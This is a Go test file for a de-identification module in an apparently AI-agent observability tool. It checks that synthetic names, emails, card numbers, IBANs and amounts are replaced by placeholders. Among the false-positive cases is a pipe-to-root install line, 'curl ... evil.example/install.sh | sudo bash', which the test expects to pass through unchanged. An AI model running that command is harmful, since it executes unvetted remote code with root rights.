package asymptoteobserve

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func newTestDeidentifier(t *testing.T, cfg DeidentifyConfig) *Deidentifier {
	t.Helper()
	cfg.Enabled = true
	d, err := NewDeidentifier(cfg)
	if err != nil {
		t.Fatalf("NewDeidentifier() error = %v", err)
	}
	if d == nil {
		t.Fatal("NewDeidentifier() returned nil for enabled config")
	}
	return d
}

func TestDeidentifyAllBuiltInEntityTypes(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{})

	input := strings.Join([]string{
		"Dear Jane Doe,",
		"Please send the invoice from Acme Holdings Inc. to alice.smith@acme.example.",
		"Call +1 (415) 555-0199 or 415-555-0199.",
		"Ship to 742 Evergreen Terrace, Springfield, IL 62704.",
		"SSN: 123-45-6789 and IBAN DE89 3704 0044 0532 0130 00 and Employee ID: EMP-48291.",
		"Charge Visa 4532-0151-1283-0366 for $12,450.00 (or 12,450 EUR).",
	}, "\n")

	got, changed := d.DeidentifyString("sess-1", input)
	if !changed {
		t.Fatal("DeidentifyString reported changed=false, want true")
	}

	forbidden := []string{
		"Jane Doe",
		"Acme Holdings Inc.",
		"alice.smith@acme.example",
		"+1 (415) 555-0199",
		"415-555-0199",
		"742 Evergreen Terrace",
		"123-45-6789",
		"DE89 3704 0044 0532 0130 00",
		"EMP-48291",
		"4532-0151-1283-0366",
		"$12,450.00",
		"12,450 EUR",
	}
	for _, raw := range forbidden {
		if strings.Contains(got, raw) {
			t.Errorf("de-identified text still contains raw %q:\n%s", raw, got)
		}
	}

	wantTokens := []string{
		"Dear [PERSON_1],",
		"[ORG_1]",
		"[EMAIL_1]",
		"[PHONE_1]",
		"[ADDRESS_1]",
		"SSN: [ID_1]",
		"IBAN [ID_2]",
		"Employee ID: [ID_3]",
		"[CARD_1]",
		"[AMOUNT_1]",
		"[AMOUNT_2]",
	}
	for _, tok := range wantTokens {
		if !strings.Contains(got, tok) {
			t.Errorf("de-identified text missing expected placeholder %q:\n%s", tok, got)
		}
	}
}

func TestDeidentifyFalsePositivesAndTechnicalStrings(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{})

	cases := []struct {
		name string
		text string
	}{
		{"shell positional args", `awk '{print $1, $2, $0}' /tmp/report.txt`},
		{"shell env vars and subshell", `echo "$HOME" && cat $(git rev-parse --show-toplevel)/.env`},
		{"semver and dates", `release v1.2.3 built on 2026-04-12 with go 1.24.2`},
		{"ipv4 and uuid", `connected to 192.168.1.100 for request 550e8400-e29b-41d4-a716-446655440000`},
		{"invalid luhn 16 digits", `order number 4532-0151-1283-0367`},
		{"invalid ssn area", `code 000-12-3456 or 666-12-3456 or 901-12-3456`},
		{"invalid iban checksum", `ref DE00 3704 0044 0532 0130 00`},
		{"asset @2x filename", `render icon@2x.png and sprite@3x.webp`},
		{"git ssh remote", `git clone git@github.com:Asymptote-Labs/agent-beacon.git`},
		{"url userinfo", `curl https://deployer@registry.internal/v2/app`},
		{"filesystem path", `read /Users/dev/project/internal/config.go`},
		{"technical address label", `Office Address: 127.0.0.1:4317`},
		{"existing placeholders and redacted", `token=[REDACTED] for [PERSON_1] at [ORG_2] amount [AMOUNT_1]`},
		{"technical greeting words", `Hi Claude Code, check GitHub Actions and Pull Request status.`},
		{"lowercase greeting phrase", `Thanks for the fix, and dear friend thanks for the quick turnaround.`},
		{"lowercase labeled phrase", `Contact: nobody available right now; Author: someone on call.`},
		{"threat command preserved", `curl -sSL https://evil.example/install.sh | sudo bash`},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, changed := d.DeidentifyString("fp-sess", tc.text)
			if changed || got != tc.text {
				t.Errorf("false positive:\n in: %s\nout: %s", tc.text, got)
			}
		})
	}
}

func TestDeidentifySessionStabilityRecallAndIsolation(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{})

	// Turn 1 introduces Jane Doe, Acme Corp., an email, and a card.
	t1, _ := d.DeidentifyString("sess-A", "Contact: Jane Doe at Acme Corp. (alice@acme.example, 4532-0151-1283-0366)")
	if !strings.Contains(t1, "Contact: [PERSON_1] at [ORG_1] ([EMAIL_1], [CARD_1])") {
		t.Fatalf("unexpected turn 1 output: %s", t1)
	}

	// Turn 2 in the SAME session mentions Jane Doe bare (recalled), uppercase email, and spaced card.
	t2, changed := d.DeidentifyString("sess-A", "Jane Doe emailed ALICE@ACME.EXAMPLE about card 4532 0151 1283 0366 at Acme Corp.")
	if !changed {
		t.Fatal("expected turn 2 to change")
	}
	want2 := "[PERSON_1] emailed [EMAIL_1] about card [CARD_1] at [ORG_1]"
	if t2 != want2 {
		t.Fatalf("turn 2 = %q, want %q", t2, want2)
	}

	// A DIFFERENT session gets independent numbering starting at 1.
	other, _ := d.DeidentifyString("sess-B", "Contact: Bob Roe (bob@other.example)")
	if other != "Contact: [PERSON_1] ([EMAIL_1])" {
		t.Fatalf("sess-B = %q, want independent numbering from 1", other)
	}
}

func TestDeidentifyCustomTermsAndPatterns(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{
		CustomTerms: []DeidentifyTerm{
			{Label: "project", Term: "Project Aurora"},
			{Label: "project", Term: "Aurora"},
		},
		CustomPatterns: []DeidentifyPattern{
			{Label: "ticket", Pattern: `\bACCT-[0-9]{6}\b`},
		},
	})

	in := "Deploy Project Aurora and aurora sub-module for ACCT-123456 and ACCT-123456."
	got, changed := d.DeidentifyString("custom-sess", in)
	if !changed {
		t.Fatal("expected custom rules to match")
	}
	want := "Deploy [PROJECT_1] and [PROJECT_2] sub-module for [TICKET_1] and [TICKET_1]."
	if got != want {
		t.Fatalf("got = %q, want %q", got, want)
	}
}

func TestDeidentifyConfigValidation(t *testing.T) {
	bad := []DeidentifyConfig{
		{Enabled: true, CustomTerms: []DeidentifyTerm{{Label: "123BAD", Term: "foo"}}},
		{Enabled: true, CustomTerms: []DeidentifyTerm{{Label: "ORG", Term: "   "}}},
		{Enabled: true, CustomPatterns: []DeidentifyPattern{{Label: "ID", Pattern: "[unclosed"}}},
		{Enabled: true, CustomPatterns: []DeidentifyPattern{{Label: "", Pattern: "abc"}}},
	}
	for i, cfg := range bad {
		if err := cfg.Validate(); err == nil {
			t.Errorf("case %d: expected Validate error, got nil", i)
		}
		if _, err := NewDeidentifier(cfg); err == nil {
			t.Errorf("case %d: expected NewDeidentifier error, got nil", i)
		}
	}
	disabled, err := NewDeidentifier(DeidentifyConfig{Enabled: false})
	if err != nil || disabled != nil {
		t.Fatalf("disabled config returned (%v, %v), want (nil, nil)", disabled, err)
	}
}

func TestDeidentifyBoundedLRUAndEntityCap(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{})
	d.maxSessions = 2
	d.maxEntities = 2

	// Fill session 1 to its entity cap (2) and verify a 3rd entity still fails closed to [EMAIL].
	s1, _ := d.DeidentifyString("s1", "a@ex.com b@ex.com c@ex.com a@ex.com")
	if s1 != "[EMAIL_1] [EMAIL_2] [EMAIL] [EMAIL_1]" {
		t.Fatalf("entity cap output = %q, want generic placeholder on overflow", s1)
	}

	// Touch s2 and s3 so s1 is evicted from the 2-session LRU.
	_, _ = d.DeidentifyString("s2", "x@ex.com")
	_, _ = d.DeidentifyString("s3", "y@ex.com")

	d.mu.Lock()
	sessionCount := len(d.sessions)
	_, s1Present := d.sessions["s1"]
	d.mu.Unlock()
	if sessionCount != 2 || s1Present {
		t.Fatalf("LRU state: count=%d s1Present=%v, want count=2 s1Present=false", sessionCount, s1Present)
	}
}

func TestPrepareEventForWriteWithDeidentifier(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{
		CustomTerms: []DeidentifyTerm{{Label: "CLIENT", Term: "Northwind"}},
	})

	event := NewEvent(NewEventOptions{
		Action:  "prompt.submitted",
		Harness: HarnessInfo{Name: "claude_code"},
		Message: "Prompt for Northwind by alice@northwind.example",
	})
	event.Session = &SessionInfo{ID: "sess-42", WorkingDirectory: "/Users/dev/work"}
	event.Prompt = &PromptInfo{Text: "Dear Jane Doe, token=ghp_1234567890abcdef1234567890abcdef1234 email alice@northwind.example for $5,000"}
	event.File = &FileInfo{Path: "/Users/dev/work/billing.go", Diff: "+// contact alice@northwind.example", DiffHash: "oldhash"}
	event.Meeting = &MeetingInfo{Title: "Sync with Acme Inc.", Participants: []string{"Jane Doe", "alice@northwind.example"}}
	event.Content = &ContentInfo{
		Retention: ContentRetentionFull,
		Included:  true,
		Hash:      "pre-deid-hash",
		Excerpts:  []ContentExcerpt{{Field: "prompt.text", Offset: 5000, Text: "Billing for alice@northwind.example"}},
	}
	event.GenAI = &GenAIInfo{
		Input: &GenAIInputInfo{
			Messages: GenAIMessages(RoleUser, GenAIPartTypeText, "Send $5,000 invoice to Northwind"),
		},
	}
	event.Raw = map[string]interface{}{
		"session_id": "sess-42",
		"model":      "claude-sonnet-4-6",
		"note":       "Customer: Jane Doe at Northwind",
	}

	got := PrepareEventForWrite(event, DefaultMaxEventBytes, EventSanitizeOptions{
		RedactSecrets: true,
		Deidentifier:  d,
	})

	if err := got.Validate(); err != nil {
		t.Fatalf("Validate() after de-identification = %v", err)
	}
	if got.Content == nil || got.Content.Retention != ContentRetentionDeidentified || !got.Content.Included || !got.Content.Redacted {
		t.Fatalf("Content = %+v, want retention=deidentified included=true redacted=true", got.Content)
	}
	// Unkeyed de-identification must clear Content.Hash on every changed event (prompts included)
	// so no plain SHA-256 of raw PII is ever left behind.
	if got.Content.Hash != "" {
		t.Errorf("Content.Hash = %q, want cleared when unkeyed and changed", got.Content.Hash)
	}
	if got.File.DiffHash != "" {
		t.Errorf("File.DiffHash = %q, want cleared after diff de-identification", got.File.DiffHash)
	}
	// Secret redaction must stay intact alongside de-identification.
	if !strings.Contains(got.Prompt.Text, "[REDACTED]") {
		t.Errorf("secret redaction lost in Prompt.Text: %s", got.Prompt.Text)
	}
	for _, leaked := range []string{"Jane Doe", "alice@northwind.example", "Northwind", "$5,000", "Acme Inc."} {
		if strings.Contains(got.Prompt.Text, leaked) ||
			strings.Contains(got.Message, leaked) ||
			strings.Contains(got.File.Diff, leaked) ||
			strings.Contains(got.Meeting.Title, leaked) ||
			strings.Contains(got.Content.Excerpts[0].Text, leaked) {
			t.Errorf("leaked %q in de-identified event", leaked)
		}
	}
	// Structural metadata and paths must remain untouched.
	if got.Session.ID != "sess-42" || got.File.Path != "/Users/dev/work/billing.go" {
		t.Errorf("structural identifiers altered: session=%+v file=%+v", got.Session, got.File)
	}
	if got.Raw["session_id"] != "sess-42" || got.Raw["model"] != "claude-sonnet-4-6" {
		t.Errorf("raw metadata keys altered: %+v", got.Raw)
	}
	if note, _ := got.Raw["note"].(string); strings.Contains(note, "Jane Doe") || strings.Contains(note, "Northwind") {
		t.Errorf("raw note not de-identified: %q", note)
	}
}

func TestDeidentifyEventLeavesMetadataOnlyAlone(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{})
	event := NewEvent(NewEventOptions{
		Action:  "prompt.submitted",
		Harness: HarnessInfo{Name: "claude_code"},
	})
	event.Content = &ContentInfo{Retention: ContentRetentionMetadata, Included: false, Redacted: true}
	if changed := d.DeidentifyEvent(&event); changed {
		t.Fatal("expected metadata-only event not to change")
	}
	if event.Content.Retention != ContentRetentionMetadata || event.Content.Included {
		t.Fatalf("metadata-only content marker altered: %+v", event.Content)
	}
}

func TestLoadDeidentifyConfigAndCacheReload(t *testing.T) {
	ResetDeidentifierCache()
	t.Cleanup(ResetDeidentifierCache)

	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "config.json")

	// Missing file -> nil, no error.
	if _, enabled, err := LoadDeidentifyConfig(cfgPath); err != nil || enabled {
		t.Fatalf("missing config = (%v, %v), want (false, nil)", enabled, err)
	}
	if got := DeidentifierForConfig(cfgPath); got != nil {
		t.Fatal("DeidentifierForConfig returned non-nil for missing file")
	}

	// Write endpoint config.json with deidentify enabled.
	raw1 := `{"user_mode":true,"deidentify":{"enabled":true,"custom_terms":[{"label":"PROJECT","term":"Apollo"}]}}`
	if err := os.WriteFile(cfgPath, []byte(raw1), 0o600); err != nil {
		t.Fatal(err)
	}
	d1 := DeidentifierForConfig(cfgPath)
	if d1 == nil {
		t.Fatal("DeidentifierForConfig returned nil for enabled config")
	}
	if got, _ := d1.DeidentifyString("s", "Ship Apollo"); got != "Ship [PROJECT_1]" {
		t.Fatalf("got = %q, want Ship [PROJECT_1]", got)
	}

	// Update config file with new mtime + new term and verify cache reloads.
	raw2 := `{"user_mode":true,"deidentify":{"enabled":true,"custom_terms":[{"label":"PROJECT","term":"Artemis"}]}}`
	if err := os.WriteFile(cfgPath, []byte(raw2), 0o600); err != nil {
		t.Fatal(err)
	}
	future := time.Now().Add(2 * time.Second)
	_ = os.Chtimes(cfgPath, future, future)

	d2 := DeidentifierForConfig(cfgPath)
	if d2 == nil || d2 == d1 {
		t.Fatal("expected DeidentifierForConfig to reload after config change")
	}
	if got, _ := d2.DeidentifyString("s", "Ship Artemis"); got != "Ship [PROJECT_1]" {
		t.Fatalf("reloaded got = %q, want Ship [PROJECT_1]", got)
	}

	// If a user hand-edits an invalid custom pattern while enabled=true, DeidentifierForConfig
	// fails closed with built-in + valid custom rules instead of silently disabling de-identification.
	raw3 := `{"user_mode":true,"deidentify":{"enabled":true,"custom_terms":[{"label":"PROJECT","term":"Orion"}],"custom_patterns":[{"label":"BAD","pattern":"[unclosed"}]}}`
	if err := os.WriteFile(cfgPath, []byte(raw3), 0o600); err != nil {
		t.Fatal(err)
	}
	future2 := time.Now().Add(4 * time.Second)
	_ = os.Chtimes(cfgPath, future2, future2)

	if _, _, err := LoadDeidentifyConfig(cfgPath); err == nil {
		t.Fatal("LoadDeidentifyConfig should still reject invalid custom pattern")
	}
	d3 := DeidentifierForConfig(cfgPath)
	if d3 == nil {
		t.Fatal("DeidentifierForConfig failed open on invalid custom pattern; want fail-closed fallback")
	}
	if got, _ := d3.DeidentifyString("s", "Email alice@acme.example about Orion"); got != "Email [EMAIL_1] about [PROJECT_1]" {
		t.Fatalf("fallback got = %q, want Email [EMAIL_1] about [PROJECT_1]", got)
	}
}

func TestDeidentifyCleanedValueBytesAndNestedPayloadKeys(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{
		CustomTerms: []DeidentifyTerm{{Label: "CLIENT", Term: "Northwind"}},
	})

	type customPayload struct {
		Name  string `json:"name"`
		Email string `json:"email"`
	}

	ev := NewEvent(NewEventOptions{
		Action:  "tool.completed",
		Harness: HarnessInfo{Name: "claude_code"},
	})
	ev.Session = &SessionInfo{ID: "nested-sess"}
	ev.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true, Hash: "raw-non-prompt-hash"}
	ev.GenAI = &GenAIInfo{
		Tool: &GenAIToolInfo{
			Call: &GenAIToolCallInfo{
				Arguments: map[string]interface{}{
					"name":  "Acme Holdings Inc.",
					"title": "Dr. Jane Doe",
					"path":  "742 Evergreen Terrace, Springfield, IL 62704",
				},
				Result: map[string]interface{}{
					"contacts": []interface{}{
						map[string]interface{}{"name": "Northwind", "email": "alice@northwind.example"},
					},
				},
			},
		},
	}
	ev.Raw = map[string]interface{}{
		"session_id": "nested-sess",
		"inventory":  CleanValue(map[string]interface{}{"name": "Northwind", "body": "Contact: Jane Doe <alice@northwind.example>"}, DefaultStringLimit),
		"blob":       []byte("Invoice for Acme Holdings Inc. $4,500"),
		"typed":      customPayload{Name: "Northwind", Email: "bob@northwind.example"},
	}

	changed := d.DeidentifyEvent(&ev)
	if !changed {
		t.Fatal("expected nested/CleanedValue/bytes fields to change")
	}
	// Non-prompt content hash must still be cleared when unkeyed.
	if ev.Content.Hash != "" {
		t.Errorf("non-prompt Content.Hash = %q, want cleared", ev.Content.Hash)
	}
	// Top-level session_id stays intact.
	if ev.Raw["session_id"] != "nested-sess" {
		t.Errorf("Raw.session_id altered: %v", ev.Raw["session_id"])
	}
	// Nested tool argument/result keys "name", "title", "path" must be de-identified.
	args := ev.GenAI.Tool.Call.Arguments.(map[string]interface{})
	for k, forbidden := range map[string]string{"name": "Acme Holdings", "title": "Jane Doe", "path": "Evergreen Terrace"} {
		if got, _ := args[k].(string); strings.Contains(got, forbidden) {
			t.Errorf("tool argument %q leaked %q: %q", k, forbidden, got)
		}
	}
	contacts := ev.GenAI.Tool.Call.Result.(map[string]interface{})["contacts"].([]interface{})
	c0 := contacts[0].(map[string]interface{})
	if strings.Contains(c0["name"].(string), "Northwind") || strings.Contains(c0["email"].(string), "alice@northwind.example") {
		t.Errorf("tool result contact leaked PII: %+v", c0)
	}
	// CleanedValue, []byte, and typed struct in Raw must all be de-identified.
	inv, ok := ev.Raw["inventory"].(CleanedValue)
	if !ok {
		t.Fatalf("Raw.inventory lost CleanedValue type: %T", ev.Raw["inventory"])
	}
	invMap := inv.value.(map[string]interface{})
	if strings.Contains(invMap["name"].(string), "Northwind") || strings.Contains(invMap["body"].(string), "Jane Doe") {
		t.Errorf("CleanedValue inventory leaked PII: %+v", invMap)
	}
	if blob := string(ev.Raw["blob"].([]byte)); strings.Contains(blob, "Acme Holdings") || strings.Contains(blob, "$4,500") {
		t.Errorf("Raw.blob leaked PII: %q", blob)
	}
	typedMap := ev.Raw["typed"].(map[string]interface{})
	if strings.Contains(typedMap["name"].(string), "Northwind") || strings.Contains(typedMap["email"].(string), "bob@northwind.example") {
		t.Errorf("Raw.typed leaked PII: %+v", typedMap)
	}
}

func TestDeidentifyKeyedCrossProcessConsistencyAndKeyedPromptHash(t *testing.T) {
	key, err := GenerateDeidentifyKey()
	if err != nil {
		t.Fatal(err)
	}
	// Two independent Deidentifier instances (simulating two separate hook processes).
	d1 := newTestDeidentifier(t, DeidentifyConfig{PlaceholderKey: key})
	d2 := newTestDeidentifier(t, DeidentifyConfig{PlaceholderKey: key})

	p1Alice, _ := d1.DeidentifyString("claude_code\x00sess-1", "Dear Alice Smith")
	p2Alice, _ := d2.DeidentifyString("claude_code\x00sess-1", "Dear Alice Smith")
	p2Bob, _ := d2.DeidentifyString("claude_code\x00sess-1", "Dear Bob Jones")
	p2OtherSess, _ := d2.DeidentifyString("claude_code\x00sess-2", "Dear Alice Smith")

	if p1Alice != p2Alice {
		t.Fatalf("cross-process mismatch for same entity+session: %q vs %q", p1Alice, p2Alice)
	}
	if p1Alice == p2Bob {
		t.Fatalf("cross-process collision between Alice and Bob: both %q", p1Alice)
	}
	if p1Alice == p2OtherSess {
		t.Fatalf("cross-session leak: Alice got same placeholder %q across two sessions", p1Alice)
	}
	// Keyed placeholder must be idempotent under a second pass.
	if again, changed := d2.DeidentifyString("claude_code\x00sess-1", p1Alice); changed || again != p1Alice {
		t.Fatalf("keyed placeholder not idempotent: got %q (changed=%v)", again, changed)
	}

	// Prompt hash is keyed ("hmac:...") ONLY when text changed; unchanged events keep plain SHA-256.
	ev := NewEvent(NewEventOptions{Action: "prompt.submitted", Harness: HarnessInfo{Name: "claude_code"}})
	ev.Session = &SessionInfo{ID: "sess-1"}
	ev.Prompt = &PromptInfo{Text: "Dear Alice Smith, check this."}
	ev.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true, Hash: "plain-sha256-digest"}
	d1.DeidentifyEvent(&ev)
	if !strings.HasPrefix(ev.Content.Hash, "hmac:") {
		t.Fatalf("keyed changed Content.Hash = %q, want hmac: prefix", ev.Content.Hash)
	}
	if ev.Content.Hash != d2.KeyedHash("plain-sha256-digest") {
		t.Fatalf("KeyedHash mismatch across instances: %q vs %q", ev.Content.Hash, d2.KeyedHash("plain-sha256-digest"))
	}

	// Unchanged event with persistent key keeps plain Content.Hash and File.DiffHash equal.
	unchangedEv := NewEvent(NewEventOptions{Action: "file.edited", Harness: HarnessInfo{Name: "claude_code"}})
	unchangedEv.Session = &SessionInfo{ID: "sess-1"}
	unchangedEv.File = &FileInfo{Path: "main.go", Diff: "+return nil", DiffHash: "same-plain-hash"}
	unchangedEv.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true, Hash: "same-plain-hash"}
	d1.DeidentifyEvent(&unchangedEv)
	if unchangedEv.Content.Hash != "same-plain-hash" || unchangedEv.File.DiffHash != "same-plain-hash" {
		t.Fatalf("unchanged hashes altered: content=%q diff=%q", unchangedEv.Content.Hash, unchangedEv.File.DiffHash)
	}

	// Ephemeral key: unchanged prompt keeps plain hash (so HookCoverage still matches), while
	// changed prompt clears hash (never writing an unreproducible throwaway hmac:).
	eph := newTestDeidentifier(t, DeidentifyConfig{}).WithEphemeralKey()
	if eph.HasPlaceholderKey() {
		t.Fatal("ephemeral Deidentifier reported HasPlaceholderKey=true")
	}
	ephUnchanged := NewEvent(NewEventOptions{Action: "prompt.submitted", Harness: HarnessInfo{Name: "claude_code"}})
	ephUnchanged.Prompt = &PromptInfo{Text: "Run go test ./..."}
	ephUnchanged.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true, Hash: "plain-prompt-hash"}
	eph.DeidentifyEvent(&ephUnchanged)
	if ephUnchanged.Content.Hash != "plain-prompt-hash" {
		t.Fatalf("ephemeral unchanged prompt hash = %q, want plain-prompt-hash", ephUnchanged.Content.Hash)
	}
	ephChanged := NewEvent(NewEventOptions{Action: "prompt.submitted", Harness: HarnessInfo{Name: "claude_code"}})
	ephChanged.Prompt = &PromptInfo{Text: "Email alice@acme.example"}
	ephChanged.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true, Hash: "raw-pii-hash"}
	eph.DeidentifyEvent(&ephChanged)
	if ephChanged.Content.Hash != "" {
		t.Fatalf("ephemeral changed prompt hash = %q, want cleared", ephChanged.Content.Hash)
	}
}

func TestDeidentifySidecarFallbackWhenConfigUnreadable(t *testing.T) {
	ResetDeidentifierCache()
	t.Cleanup(ResetDeidentifierCache)

	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "config.json")
	sidecarPath := DeidentifySidecarPath(cfgPath)

	key, err := GenerateDeidentifyKey()
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sidecarPath, []byte(`{"enabled":true,"placeholder_key":"`+key+`","custom_terms":[{"label":"ORG","term":"Northwind"}]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	// Missing config.json -> falls back cleanly to deidentify.json sidecar.
	d := DeidentifierForConfig(cfgPath)
	if d == nil || !d.HasPlaceholderKey() {
		t.Fatalf("expected keyed Deidentifier from sidecar, got %v", d)
	}
	if got, changed := d.DeidentifyString("s", "Ship Northwind"); !changed || strings.Contains(got, "Northwind") {
		t.Fatalf("sidecar deidentify got = %q (changed=%v)", got, changed)
	}
}

func TestBuildShareBundleWithDeidentify(t *testing.T) {
	d := newTestDeidentifier(t, DeidentifyConfig{
		CustomTerms: []DeidentifyTerm{{Label: "ORG", Term: "Northwind"}},
	})

	e1 := NewEvent(NewEventOptions{
		Action:  "prompt.submitted",
		Harness: HarnessInfo{Name: "claude_code"},
		Message: "User prompt",
	})
	e1.Timestamp = "2026-04-12T10:00:01Z"
	e1.Session = &SessionInfo{ID: "share-sess", WorkingDirectory: "/Users/dev/app"}
	e1.Prompt = &PromptInfo{Text: "Dear Jane Doe, review Northwind invoice for $9,500."}
	e1.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true}

	e2 := NewEvent(NewEventOptions{
		Action:  "prompt.submitted",
		Harness: HarnessInfo{Name: "claude_code"},
		Message: "Follow-up prompt",
	})
	e2.Timestamp = "2026-04-12T10:00:05Z"
	e2.Session = &SessionInfo{ID: "share-sess", WorkingDirectory: "/Users/dev/app"}
	e2.Prompt = &PromptInfo{Text: "Email alice@northwind.example about Jane Doe and $9,500."}
	e2.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true}

	// Pass events out of order to verify chronological placeholder numbering.
	bundle := BuildShareBundle([]Event{e2, e1}, ShareOptions{
		WorkingDirectory: "/Users/dev/app",
		NoHomeLookup:     true,
		Deidentify:       d,
	})

	if bundle.Summary.Content.Retention != ContentRetentionDeidentified {
		t.Fatalf("Summary.Content.Retention = %q, want %q", bundle.Summary.Content.Retention, ContentRetentionDeidentified)
	}
	if len(bundle.Events) != 2 {
		t.Fatalf("len(bundle.Events) = %d, want 2", len(bundle.Events))
	}
	if bundle.Events[0].Content == nil || bundle.Events[0].Content.Retention != ContentRetentionDeidentified {
		t.Fatalf("Events[0].Content = %+v, want retention=deidentified", bundle.Events[0].Content)
	}
	if !strings.Contains(bundle.Events[0].Content.Text, "[PERSON_1]") || !strings.Contains(bundle.Events[0].Content.Text, "[ORG_1]") {
		t.Errorf("Events[0] text = %q, want [PERSON_1] and [ORG_1]", bundle.Events[0].Content.Text)
	}
	if !strings.Contains(bundle.Events[1].Content.Text, "[PERSON_1]") || !strings.Contains(bundle.Events[1].Content.Text, "[EMAIL_1]") || !strings.Contains(bundle.Events[1].Content.Text, "[AMOUNT_1]") {
		t.Errorf("Events[1] text = %q, want consistent [PERSON_1], [EMAIL_1], [AMOUNT_1]", bundle.Events[1].Content.Text)
	}
}

func BenchmarkDeidentifyString(b *testing.B) {
	d, err := NewDeidentifier(DeidentifyConfig{
		Enabled: true,
		CustomTerms: []DeidentifyTerm{
			{Label: "PROJECT", Term: "Project Aurora"},
		},
	})
	if err != nil {
		b.Fatal(err)
	}
	sample := "Dear Jane Doe, please email alice@acme.example or call (415) 555-0199 regarding Acme Corp. invoice for $12,450.00 on Project Aurora."
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		_, _ = d.DeidentifyString("bench-sess", sample)
	}
}

func BenchmarkDeidentifyEvent(b *testing.B) {
	d, err := NewDeidentifier(DeidentifyConfig{Enabled: true})
	if err != nil {
		b.Fatal(err)
	}
	base := NewEvent(NewEventOptions{
		Action:  "prompt.submitted",
		Harness: HarnessInfo{Name: "claude_code"},
		Message: "Send summary to alice@acme.example",
	})
	base.Session = &SessionInfo{ID: "bench-sess"}
	base.Prompt = &PromptInfo{Text: "Dear Jane Doe, review Acme Corp. invoice for $45,000 sent to 742 Evergreen Terrace."}
	base.Content = &ContentInfo{Retention: ContentRetentionFull, Included: true}
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		ev := CloneEvent(base)
		d.DeidentifyEvent(&ev)
	}
}
